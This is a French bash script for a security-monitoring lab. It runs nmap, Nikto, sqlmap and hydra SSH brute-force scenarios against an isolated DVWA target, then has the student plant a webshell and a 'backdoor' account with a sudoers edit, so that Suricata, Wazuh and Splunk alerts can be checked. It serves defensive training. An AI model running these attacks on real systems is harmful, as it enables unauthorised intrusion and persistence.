#!/bin/bash
# run_attacks.sh — enchaine les scenarios d'attaque du TP1 et du TP2, avec pause avant chaque etape.
# A copier et lancer SUR KALI (192.168.10.10), contre la cible 192.168.10.20, UNIQUEMENT dans le labo isole.
# Usage : bash run_attacks.sh
#   - Verifie d'abord que l'interface NAT de chaque VM est desactivee.
#   - Appuie sur Entree pour lancer chaque etape ; Ctrl+C pour arreter a tout moment.

CIBLE="192.168.10.20"
CYAN="\033[1;36m"; YELLOW="\033[1;33m"; GREEN="\033[1;32m"; RED="\033[1;31m"; NC="\033[0m"

banner() {
    echo
    echo -e "${CYAN}==============================================${NC}"
    echo -e "${CYAN} $1${NC}"
    echo -e "${CYAN}==============================================${NC}"
}

pause() {
    echo -e "${YELLOW}>> $1${NC}"
    read -p "   Appuie sur Entree pour lancer cette etape (Ctrl+C pour arreter)... " _
}

run() {
    echo -e "${GREEN}\$ $*${NC}"
    "$@"
    echo
}

echo -e "${RED}RAPPEL : laboratoire isole uniquement. Cible fixe : $CIBLE. NAT doit etre desactive sur chaque VM.${NC}"
read -p "Confirme que le NAT est coupe sur toutes les VM (oui/non) : " confirm
if [ "$confirm" != "oui" ]; then
    echo "Arret : desactive le NAT puis relance ce script."
    exit 1
fi

# ---------------------------------------------------------------- TP1 - S1
banner "TP 1 - Scenario S1 : reconnaissance reseau (nmap)"
pause "Scan SYN + detection de version sur les ports 1-1000 de $CIBLE"
run nmap -sS -sV -p 1-1000 "$CIBLE"
echo -e "${CYAN}Attendu : regle Suricata 1000001, signatures ET Scan, notice Zeek (Echecs_Connexion).${NC}"

# ---------------------------------------------------------------- TP1 - S2
banner "TP 1 - Scenario S2 : enumeration web (Nikto)"
pause "Scan Nikto de DVWA, User-Agent impose"
run nikto -h "http://$CIBLE/dvwa/" -useragent "Nikto"
echo -e "${CYAN}Attendu : regle Suricata 1000002 (User-Agent Nikto detecte).${NC}"

# ---------------------------------------------------------------- TP1 - S3
banner "TP 1 - Scenario S3 : tentative d'injection SQL (sqlmap)"
pause "sqlmap sur le parametre id de DVWA (tentative, sans exploitation si DVWA non connectee a sa base)"
run sqlmap -u "http://$CIBLE/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" --batch
echo -e "${CYAN}Attendu : regle Suricata 1000003 (tentative d'injection SQL HTTP).${NC}"

# ---------------------------------------------------------------- TP2 - S1+S2
banner "TP 2 - Scenario S1+S2 : scan cible puis force brute SSH (hydra)"
pause "Scan des ports 22 et 80 uniquement"
run nmap -p 22,80 "$CIBLE"
echo -e "${CYAN}Attendu : regle Suricata 1000004 (scan sur 2 ports).${NC}"
pause "Force brute SSH avec hydra (utilisateur 'student', wordlist rockyou.txt) - ADAPTE user/wordlist si besoin"
run hydra -l student -P /usr/share/wordlists/rockyou.txt "ssh://$CIBLE"
echo -e "${CYAN}Attendu : Wazuh regle 5763 (force brute SSH), blocage firewall-drop 300s, puis alerte de correlation Splunk.${NC}"

# ---------------------------------------------------------------- TP2 - S3
banner "TP 2 - Scenario S3 : attaque web puis depot d'un webshell"
pause "Re-exploitation sqlmap sur DVWA"
run sqlmap -u "http://$CIBLE/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" --batch
echo -e "${YELLOW}Etape manuelle requise : cree maintenant shell.php dans /var/www/html sur le serveur cible (via SSH ou la console).${NC}"
pause "Une fois shell.php depose sur la cible, continue pour voir la regle Wazuh 100101 se declencher"
echo -e "${CYAN}Attendu : regle Wazuh 100101 (FIM, fichier PHP cree/modifie, niveau 12).${NC}"

# ---------------------------------------------------------------- TP2 - S4
banner "TP 2 - Scenario S4 : persistance (compte et sudoers)"
echo -e "${YELLOW}Etape manuelle sur le serveur cible (connecte en SSH) :${NC}"
echo "   sudo useradd backdoor"
echo "   sudo visudo   # ou editer /etc/sudoers pour ajouter une ligne"
pause "Une fois fait sur la cible, continue pour verifier dans Wazuh/Splunk"
echo -e "${CYAN}Attendu : regle Wazuh 100102 (creation de compte) et alerte FIM sur /etc/sudoers (niveau 7).${NC}"

banner "Scenarios termines"
echo "Verifie maintenant dans Splunk (index=nids_suricata, index=hids_wazuh) et dans Grafana"
echo "(Supervision NIDS, Supervision HIDS, Vue d'ensemble du SOC) que chaque alerte est bien apparue."
